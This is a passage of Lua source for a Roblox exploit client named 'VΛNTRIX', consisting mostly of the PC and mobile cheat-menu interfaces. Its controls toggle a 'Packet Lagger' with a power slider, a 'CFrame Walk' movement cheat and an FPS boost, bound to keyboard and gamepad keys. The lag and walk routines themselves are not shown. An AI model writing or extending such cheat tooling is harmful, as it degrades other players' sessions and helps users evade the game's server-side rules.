        if playerGui:FindFirstChild("VantrixGUI") then playerGui.VantrixGUI:Destroy() end
        createMobileGui()
    end)

    local listeningForKey = false
    local currentKey = Enum.KeyCode.G
    local isLocked = false
    local function updateLockState()
        if isLocked then lockBtn.Text = "Locked"; lockStroke.Color = Color3.fromRGB(200, 50, 50)
        else lockBtn.Text = "Unlock"; lockStroke.Color = Color3.fromRGB(70, 70, 70) end
    end
    lockBtn.MouseButton1Click:Connect(function() isLocked = not isLocked; updateLockState() end)

    local function toggleLag()
        if not isLagging then
            startLag(); btnActivate.Text = "Disable"; isLocked = true; updateLockState()
            TweenService:Create(btnActivate, TweenInfo.new(0.3), {BackgroundColor3 = Color3.fromRGB(40, 15, 15)}):Play()
            TweenService:Create(btnStroke, TweenInfo.new(0.3), {Color = Color3.fromRGB(200, 50, 50)}):Play()
        else
            stopLag(); btnActivate.Text = "Activate"; isLocked = false; updateLockState()
            TweenService:Create(btnActivate, TweenInfo.new(0.3), {BackgroundColor3 = Color3.fromRGB(20, 20, 22)}):Play()
            TweenService:Create(btnStroke, TweenInfo.new(0.3), {Color = Color3.fromRGB(70, 70, 70)}):Play()
        end
    end
    btnActivate.MouseButton1Click:Connect(toggleLag)

    keyBtn.MouseButton1Click:Connect(function() listeningForKey = true; keyBtn.Text = "Press key..."; keyStroke.Color = Color3.fromRGB(200, 200, 50) end)
    UserInputService.InputBegan:Connect(function(input, processed)
        if listeningForKey then
            if input.UserInputType == Enum.UserInputType.Keyboard then
                currentKey = input.KeyCode; keyBtn.Text = "Key: " .. currentKey.Name; keyStroke.Color = Color3.fromRGB(70, 70, 70); listeningForKey = false
            end
        elseif not processed and input.KeyCode == currentKey then toggleLag() end
    end)

    local frames = 0
    local lastTime = tick()
    RunService.RenderStepped:Connect(function()
        frames = frames + 1
        if tick() - lastTime >= 1 then
            local fps = frames; frames = 0; lastTime = tick()
            local ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
            statsLabel.Text = string.format("FPS: %d | Ping: %d", fps, ping)
        end
    end)

    local dragging, dragInput, dragStart, startPos
    mainContainer.InputBegan:Connect(function(input)
        if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) and not isLocked then
            dragging = true; dragStart = input.Position; startPos = mainContainer.Position
        end
    end)
    mainContainer.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then dragInput = input end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and input == dragInput and not isLocked then
            local delta = input.Position - dragStart
            mainContainer.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
    UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then dragging = false end
    end)
end

-- =====================================================
--  FONCTION MOBILE GUI
-- =====================================================
function createMobileGui()
    local gui = Instance.new("ScreenGui")
    gui.Name = "VantrixGUI"
    gui.ResetOnSpawn = false
    gui.Parent = playerGui

    local mainContainer = Instance.new("Frame")
    mainContainer.Size = UDim2.new(0, 350, 0, 340) 
    mainContainer.Position = UDim2.new(0.5, -175, 0.5, -170)
    mainContainer.BackgroundTransparency = 1
    mainContainer.Parent = gui
    local uiScale = Instance.new("UIScale"); uiScale.Scale = 1; uiScale.Parent = mainContainer

    local frame = Instance.new("Frame")
    frame.Size = UDim2.new(1, 0, 1, 0)
    frame.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
    frame.BackgroundTransparency = 0.1
    frame.BorderSizePixel = 0
    frame.ClipsDescendants = true
    frame.Parent = mainContainer
    Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 15)
    local stroke = Instance.new("UIStroke", frame); stroke.Color = Color3.fromRGB(40, 40, 45)

    -- Avatar Mobile
    local avatarCircle = Instance.new("ImageLabel")
    avatarCircle.Size = UDim2.new(0, 24, 0, 24)
    avatarCircle.Position = UDim2.new(0, 10, 0, 8)
    avatarCircle.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    avatarCircle.BorderSizePixel = 0
    avatarCircle.Image = "rbxthumb://type=AvatarHeadShot&id=" .. MY_USER_ID .. "&w=150&h=150"
    avatarCircle.Parent = frame
    Instance.new("UICorner", avatarCircle).CornerRadius = UDim.new(1, 0)
    local avatarStroke = Instance.new("UIStroke", avatarCircle)
    avatarStroke.Color = Color3.fromRGB(150, 140, 220); avatarStroke.Thickness = 1.5

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(0, 80, 0, 30)
    title.Position = UDim2.new(0, 40, 0, 10)
    title.BackgroundTransparency = 1; title.Text = "VΛNTRIX"
    title.TextColor3 = Color3.fromRGB(255, 255, 255); title.Font = Enum.Font.GothamBold
    title.TextSize = 14; title.TextXAlignment = Enum.TextXAlignment.Left; title.Parent = frame

    local statsLabel = Instance.new("TextLabel")
    statsLabel.Size = UDim2.new(0, 80, 0, 24); statsLabel.Position = UDim2.new(0, 120, 0, 12)
    statsLabel.BackgroundTransparency = 1; statsLabel.Text = "FPS: 60 | Ping: 0"
    statsLabel.TextColor3 = Color3.fromRGB(200, 200, 200); statsLabel.Font = Enum.Font.GothamBold
    statsLabel.TextSize = 9; statsLabel.TextXAlignment = Enum.TextXAlignment.Left; statsLabel.Parent = frame

    local keyBtn = Instance.new("TextButton")
    keyBtn.Size = UDim2.new(0, 60, 0, 22); keyBtn.Position = UDim2.new(0, 195, 0, 10)
    keyBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28); keyBtn.Text = "Joy: Y"
    keyBtn.TextColor3 = Color3.fromRGB(255, 255, 255); keyBtn.Font = Enum.Font.GothamBold
    keyBtn.TextSize = 9; keyBtn.Parent = frame
    Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 6)
    local keyStroke = Instance.new("UIStroke", keyBtn); keyStroke.Color = Color3.fromRGB(70, 70, 70)

    local lockBtn = Instance.new("TextButton")
    lockBtn.Size = UDim2.new(0, 45, 0, 22); lockBtn.Position = UDim2.new(0, 260, 0, 10)
    lockBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28); lockBtn.Text = "Lock"
    lockBtn.TextColor3 = Color3.fromRGB(255, 255, 255); lockBtn.Font = Enum.Font.GothamBold
    lockBtn.TextSize = 9; lockBtn.Parent = frame
    Instance.new("UICorner", lockBtn).CornerRadius = UDim.new(0, 6)
    local lockStroke = Instance.new("UIStroke", lockBtn); lockStroke.Color = Color3.fromRGB(70, 70, 70)

    local resizePlus = Instance.new("TextButton")
    resizePlus.Size = UDim2.new(0, 20, 0, 22); resizePlus.Position = UDim2.new(0, 310, 0, 10)
    resizePlus.BackgroundColor3 = Color3.fromRGB(25, 25, 28); resizePlus.Text = "+"
    resizePlus.TextColor3 = Color3.fromRGB(255, 255, 255); resizePlus.Font = Enum.Font.GothamBold
    resizePlus.TextSize = 12; resizePlus.Parent = frame
    Instance.new("UICorner", resizePlus).CornerRadius = UDim.new(0, 6)

    local resizeMinus = Instance.new("TextButton")
    resizeMinus.Size = UDim2.new(0, 20, 0, 22); resizeMinus.Position = UDim2.new(0, 335, 0, 10)
    resizeMinus.BackgroundColor3 = Color3.fromRGB(25, 25, 28); resizeMinus.Text = "-"
    resizeMinus.TextColor3 = Color3.fromRGB(255, 255, 255); resizeMinus.Font = Enum.Font.GothamBold
    resizeMinus.TextSize = 14; resizeMinus.Parent = frame
    Instance.new("UICorner", resizeMinus).CornerRadius = UDim.new(0, 6)

    local targetScale = 1
    local function changeScale(delta) targetScale = math.clamp(targetScale + delta, 0.7, 1.5); TweenService:Create(uiScale, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Scale = targetScale}):Play() end
    resizePlus.MouseButton1Click:Connect(function() changeScale(0.1) end)
    resizeMinus.MouseButton1Click:Connect(function() changeScale(-0.1) end)

    local btnActivate = Instance.new("TextButton")
    btnActivate.Size = UDim2.new(0.9, 0, 0, 35); btnActivate.Position = UDim2.new(0.05, 0, 0, 45)
    btnActivate.BackgroundColor3 = Color3.fromRGB(20, 20, 22); btnActivate.Text = "Activate Packet Lagger"
    btnActivate.TextColor3 = Color3.fromRGB(255, 255, 255); btnActivate.Font = Enum.Font.GothamBold
    btnActivate.TextSize = 12; btnActivate.Parent = frame
    Instance.new("UICorner", btnActivate).CornerRadius = UDim.new(0, 10)
    local btnStroke = Instance.new("UIStroke", btnActivate); btnStroke.Color = Color3.fromRGB(70, 70, 70)

    local powerLabel = Instance.new("TextLabel")
    powerLabel.Size = UDim2.new(1, -20, 0, 20); powerLabel.Position = UDim2.new(0, 10, 0, 85)
    powerLabel.BackgroundTransparency = 1; powerLabel.Text = "Power: " .. currentPower
    powerLabel.TextColor3 = Color3.fromRGB(200, 200, 200); powerLabel.Font = Enum.Font.GothamBold
    powerLabel.TextSize = 11; powerLabel.TextXAlignment = Enum.TextXAlignment.Left; powerLabel.Parent = frame

    local sliderBg = Instance.new("Frame")
    sliderBg.Size = UDim2.new(0.9, 0, 0, 6); sliderBg.Position = UDim2.new(0.05, 0, 0, 110)
    sliderBg.BackgroundColor3 = Color3.fromRGB(40, 40, 45); sliderBg.BorderSizePixel = 0; sliderBg.Parent = frame
    Instance.new("UICorner", sliderBg).CornerRadius = UDim.new(1, 0)

    local sliderFill = Instance.new("Frame")
    sliderFill.Size = UDim2.new(0.5, 0, 1, 0); sliderFill.BackgroundColor3 = Color3.fromRGB(180, 180, 180)
    sliderFill.BorderSizePixel = 0; sliderFill.Parent = sliderBg
    Instance.new("UICorner", sliderFill).CornerRadius = UDim.new(1, 0)

    local knob = Instance.new("Frame")
    knob.Size = UDim2.new(0, 14, 0, 14); knob.Position = UDim2.new(0.5, -7, 0.5, -7)
    knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255); knob.BorderSizePixel = 0; knob.Parent = sliderBg
    Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

    local draggingSlider = false
    local function updateSlider(input)
        local pos = math.clamp((input.Position.X - sliderBg.AbsolutePosition.X) / sliderBg.AbsoluteSize.X, 0, 1)
        sliderFill.Size = UDim2.new(pos, 0, 1, 0); knob.Position = UDim2.new(pos, -7, 0.5, -7)
        currentPower = math.floor(1000 + (pos * 19000)); powerLabel.Text = "Power: " .. currentPower
    end
    sliderBg.InputBegan:Connect(function(input) if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then draggingSlider = true; updateSlider(input) end end)
    UserInputService.InputChanged:Connect(function(input) if draggingSlider and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then updateSlider(input) end end)
    UserInputService.InputEnded:Connect(function(input) if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then draggingSlider = false end end)

    local fpsBoostBtn = Instance.new("TextButton")
    fpsBoostBtn.Size = UDim2.new(0.9, 0, 0, 30); fpsBoostBtn.Position = UDim2.new(0.05, 0, 0, 130)
    fpsBoostBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28); fpsBoostBtn.Text = "FPS Boost (OFF)"
    fpsBoostBtn.TextColor3 = Color3.fromRGB(200, 200, 200); fpsBoostBtn.Font = Enum.Font.GothamBold
    fpsBoostBtn.TextSize = 11; fpsBoostBtn.Parent = frame
    Instance.new("UICorner", fpsBoostBtn).CornerRadius = UDim.new(0, 8)
    local fpsBoostStroke = Instance.new("UIStroke", fpsBoostBtn); fpsBoostStroke.Color = Color3.fromRGB(70, 70, 70)

    local function toggleFPSBoost()
        if not isBoosted then
            applyFPSBoost(); fpsBoostBtn.Text = "FPS Boost (ON)"; fpsBoostBtn.TextColor3 = Color3.fromRGB(100, 255, 100); fpsBoostStroke.Color = Color3.fromRGB(100, 255, 100)
        else
            removeFPSBoost(); fpsBoostBtn.Text = "FPS Boost (OFF)"; fpsBoostBtn.TextColor3 = Color3.fromRGB(200, 200, 200); fpsBoostStroke.Color = Color3.fromRGB(70, 70, 70)
        end
    end
    fpsBoostBtn.MouseButton1Click:Connect(toggleFPSBoost)

    local walkBox = Instance.new("Frame")
    walkBox.Size = UDim2.new(0.9, 0, 0, 50); walkBox.Position = UDim2.new(0.05, 0, 0, 170)
    walkBox.BackgroundColor3 = Color3.fromRGB(25, 25, 28); walkBox.BorderSizePixel = 0; walkBox.Parent = frame
    Instance.new("UICorner", walkBox).CornerRadius = UDim.new(0, 8)

    local walkTitle = Instance.new("TextLabel")
    walkTitle.Size = UDim2.new(0.3, 0, 0, 20); walkTitle.Position = UDim2.new(0, 5, 0, 3)
    walkTitle.BackgroundTransparency = 1; walkTitle.Text = "CFrame Walk"
    walkTitle.TextColor3 = Color3.fromRGB(200, 200, 200); walkTitle.Font = Enum.Font.GothamBold
    walkTitle.TextSize = 10; walkTitle.TextXAlignment = Enum.TextXAlignment.Left; walkTitle.Parent = walkBox

    local studsInput = Instance.new("TextBox")
    studsInput.Size = UDim2.new(0, 30, 0, 18); studsInput.Position = UDim2.new(0, 5, 0, 25)
    studsInput.BackgroundColor3 = Color3.fromRGB(15, 15, 18); studsInput.Text = tostring(walkStuds)
    studsInput.TextColor3 = Color3.fromRGB(100, 255, 100); studsInput.Font = Enum.Font.GothamBold
    studsInput.TextSize = 10; studsInput.Parent = walkBox
    Instance.new("UICorner", studsInput).CornerRadius = UDim.new(0, 4)

    local delayInput = Instance.new("TextBox")
    delayInput.Size = UDim2.new(0, 30, 0, 18); delayInput.Position = UDim2.new(0, 45, 0, 25)
    delayInput.BackgroundColor3 = Color3.fromRGB(15, 15, 18); delayInput.Text = tostring(walkDelay)
    delayInput.TextColor3 = Color3.fromRGB(100, 255, 100); delayInput.Font = Enum.Font.GothamBold
    delayInput.TextSize = 10; delayInput.Parent = walkBox
    Instance.new("UICorner", delayInput).CornerRadius = UDim.new(0, 4)

    studsInput.FocusLost:Connect(function() walkStuds = math.clamp(tonumber(studsInput.Text) or 8, 1, 500); studsInput.Text = tostring(walkStuds) end)
    delayInput.FocusLost:Connect(function() walkDelay = math.clamp(tonumber(delayInput.Text) or 0.1, 0.01, 2); delayInput.Text = tostring(walkDelay) end)

    local walkBtn = Instance.new("TextButton")
    walkBtn.Size = UDim2.new(0, 40, 0, 18); walkBtn.Position = UDim2.new(0, 85, 0, 25)
    walkBtn.BackgroundColor3 = Color3.fromRGB(50, 50, 60); walkBtn.Text = "WALK"
    walkBtn.TextColor3 = Color3.fromRGB(255, 255, 255); walkBtn.Font = Enum.Font.GothamBold
    walkBtn.TextSize = 9; walkBtn.Parent = walkBox
    Instance.new("UICorner", walkBtn).CornerRadius = UDim.new(0, 4)

    walkBtn.MouseButton1Click:Connect(function()
        if not isWalking then startWalk(); walkBtn.Text = "STOP"; walkBtn.BackgroundColor3 = Color3.fromRGB(40, 15, 15)
        else stopWalk(); walkBtn.Text = "WALK"; walkBtn.BackgroundColor3 = Color3.fromRGB(50, 50, 60) end
    end)

    local bgLabel = Instance.new("TextLabel")
    bgLabel.Size = UDim2.new(0, 100, 0, 20); bgLabel.Position = UDim2.new(0, 10, 0, 230)
    bgLabel.BackgroundTransparency = 1; bgLabel.Text = "Background"
    bgLabel.TextColor3 = Color3.fromRGB(200, 200, 200); bgLabel.Font = Enum.Font.GothamBold
    bgLabel.TextSize = 10; bgLabel.TextXAlignment = Enum.TextXAlignment.Left; bgLabel.Parent = frame

    local bgContainer = Instance.new("Frame")
    bgContainer.Size = UDim2.new(0.9, 0, 0, 35); bgContainer.Position = UDim2.new(0.05, 0, 0, 250)
    bgContainer.BackgroundTransparency = 1; bgContainer.Parent = frame

    local bgLayout = Instance.new("UIListLayout")
    bgLayout.FillDirection = Enum.FillDirection.Horizontal; bgLayout.Padding = UDim.new(0, 8)
    bgLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left; bgLayout.Parent = bgContainer

    for i = 1, 4 do
        local box = Instance.new("TextButton")
        box.Size = UDim2.new(0, 35, 0, 35); box.BackgroundColor3 = Color3.fromRGB(25, 25, 28); box.Text = ""; box.Parent = bgContainer
        Instance.new("UICorner", box).CornerRadius = UDim.new(0, 6)
        local boxStroke = Instance.new("UIStroke", box); boxStroke.Color = Color3.fromRGB(70, 70, 70)
        local img = Instance.new("ImageLabel")
        img.Size = UDim2.new(1, -4, 1, -4); img.Position = UDim2.new(0, 2, 0, 2)
        img.BackgroundTransparency = 1; img.Image = localImages[i]; img.ScaleType = Enum.ScaleType.Crop; img.Parent = box
        Instance.new("UICorner", img).CornerRadius = UDim.new(0, 4)
        
        box.MouseButton1Click:Connect(function()
            frame.BackgroundColor3 = Color3.fromRGB(10, 10, 12); frame.BackgroundTransparency = 0.1
            local bgImage = frame:FindFirstChild("BgImage"); if bgImage then bgImage:Destroy() end
            bgImage = Instance.new("ImageLabel")
            bgImage.Name = "BgImage"; bgImage.Size = UDim2.new(1, 0, 1, 0); bgImage.BackgroundTransparency = 1
            bgImage.Image = localImages[i]; bgImage.ScaleType = Enum.ScaleType.Crop; bgImage.ZIndex = 0; bgImage.Parent = frame
            Instance.new("UICorner", bgImage).CornerRadius = UDim.new(0, 15)
            for _, child in ipairs(frame:GetChildren()) do
                if child:IsA("TextLabel") or child:IsA("TextButton") or child:IsA("Frame") then
                    if child.ZIndex < 1 then child.ZIndex = 2 end
                end
            end
        end)
        box.MouseEnter:Connect(function() TweenService:Create(box, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(40, 40, 45)}):Play() end)
        box.MouseLeave:Connect(function() TweenService:Create(box, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(25, 25, 28)}):Play() end)
    end

    local transLabel = Instance.new("TextLabel")
    transLabel.Size = UDim2.new(1, -20, 0, 20); transLabel.Position = UDim2.new(0, 10, 0, 295)
    transLabel.BackgroundTransparency = 1; transLabel.Text = "Image Transparency: 0%"
    transLabel.TextColor3 = Color3.fromRGB(200, 200, 200); transLabel.Font = Enum.Font.GothamBold
    transLabel.TextSize = 10; transLabel.TextXAlignment = Enum.TextXAlignment.Left; transLabel.Parent = frame

    local transMinus = Instance.new("TextButton")
    transMinus.Size = UDim2.new(0, 30, 0, 20); transMinus.Position = UDim2.new(0.05, 0, 0, 315)
    transMinus.BackgroundColor3 = Color3.fromRGB(25, 25, 28); transMinus.Text = "-"
    transMinus.TextColor3 = Color3.fromRGB(255, 255, 255); transMinus.Font = Enum.Font.GothamBold
    transMinus.TextSize = 14; transMinus.Parent = frame
    Instance.new("UICorner", transMinus).CornerRadius = UDim.new(0, 4)

    local transPlus = Instance.new("TextButton")
    transPlus.Size = UDim2.new(0, 30, 0, 20); transPlus.Position = UDim2.new(0.05, 40, 0, 315)
    transPlus.BackgroundColor3 = Color3.fromRGB(25, 25, 28); transPlus.Text = "+"
    transPlus.TextColor3 = Color3.fromRGB(255, 255, 255); transPlus.Font = Enum.Font.GothamBold
    transPlus.TextSize = 14; transPlus.Parent = frame
    Instance.new("UICorner", transPlus).CornerRadius = UDim.new(0, 4)

    local function updateTransparency()
        local bgImage = frame:FindFirstChild("BgImage")
        if bgImage then
            bgImage.BackgroundTransparency = bgTransparency; bgImage.ImageTransparency = bgTransparency
            transLabel.Text = "Image Transparency: " .. math.floor(bgTransparency * 100) .. "%"
        end
    end
    transMinus.MouseButton1Click:Connect(function() bgTransparency = math.clamp(bgTransparency - 0.1, 0, 1); updateTransparency() end)
    transPlus.MouseButton1Click:Connect(function() bgTransparency = math.clamp(bgTransparency + 0.1, 0, 1); updateTransparency() end)

    local switchBtn = Instance.new("TextButton")
    switchBtn.Size = UDim2.new(0, 100, 0, 24); switchBtn.Position = UDim2.new(0.5, -50, 1, -34)
    switchBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28); switchBtn.Text = "Switch to PC"
    switchBtn.TextColor3 = Color3.fromRGB(200, 200, 200); switchBtn.Font = Enum.Font.GothamBold
    switchBtn.TextSize = 10; switchBtn.Parent = frame
    Instance.new("UICorner", switchBtn).CornerRadius = UDim.new(0, 6)
    local switchStroke = Instance.new("UIStroke", switchBtn); switchStroke.Color = Color3.fromRGB(70, 70, 70)
    switchBtn.MouseButton1Click:Connect(function()
        if playerGui:FindFirstChild("VantrixGUI") then playerGui.VantrixGUI:Destroy() end
        createPCGui()
    end)

    local listeningForKey = false
    local currentKey = Enum.KeyCode.ButtonY
    local isLocked = false

    local function updateLockState()
        if isLocked then lockBtn.Text = "Locked"; lockStroke.Color = Color3.fromRGB(200, 50, 50)
        else lockBtn.Text = "Unlock"; lockStroke.Color = Color3.fromRGB(70, 70, 70) end
    end
    lockBtn.MouseButton1Click:Connect(function() isLocked = not isLocked; updateLockState() end)

    local function toggleLag()
        if not isLagging then
            startLag(); btnActivate.Text = "DISABLE"; isLocked = true; updateLockState()
            TweenService:Create(btnActivate, TweenInfo.new(0.3), {BackgroundColor3 = Color3.fromRGB(40, 15, 15)}):Play()
            TweenService:Create(btnStroke, TweenInfo.new(0.3), {Color = Color3.fromRGB(200, 50, 50)}):Play()
        else
            stopLag(); btnActivate.Text = "Activate Packet Lagger"; isLocked = false; updateLockState()
            TweenService:Create(btnActivate, TweenInfo.new(0.3), {BackgroundColor3 = Color3.fromRGB(20, 20, 22)}):Play()
            TweenService:Create(btnStroke, TweenInfo.new(0.3), {Color = Color3.fromRGB(70, 70, 70)}):Play()
        end
    end
    btnActivate.MouseButton1Click:Connect(toggleLag)

    keyBtn.MouseButton1Click:Connect(function() listeningForKey = true; keyBtn.Text = "Press..."; keyStroke.Color = Color3.fromRGB(200, 200, 50) end)
    UserInputService.InputBegan:Connect(function(input, processed)
        if listeningForKey then
            if input.UserInputType == Enum.UserInputType.Gamepad1 then
                currentKey = input.KeyCode; keyBtn.Text = "Joy: " .. currentKey.Name; keyStroke.Color = Color3.fromRGB(70, 70, 70); listeningForKey = false
            end
        elseif not processed and input.KeyCode == currentKey then toggleLag() end
    end)

    local frames = 0
    local lastTime = tick()
    RunService.RenderStepped:Connect(function()
        frames = frames + 1
        if tick() - lastTime >= 1 then
            local fps = frames; frames = 0; lastTime = tick()
            local ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
            statsLabel.Text = string.format("FPS: %d | Ping: %d", fps, ping)
        end
    end)

    local dragging, dragInput, dragStart, startPos
    mainContainer.InputBegan:Connect(function(input)
        if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) and not isLocked then
            dragging = true; dragStart = input.Position; startPos = mainContainer.Position
        end
    end)
    mainContainer.InputChanged:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then dragInput = input end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and input == dragInput and not isLocked then
            local delta = input.Position - dragStart
            mainContainer.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
    UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then dragging = false end
    end)
end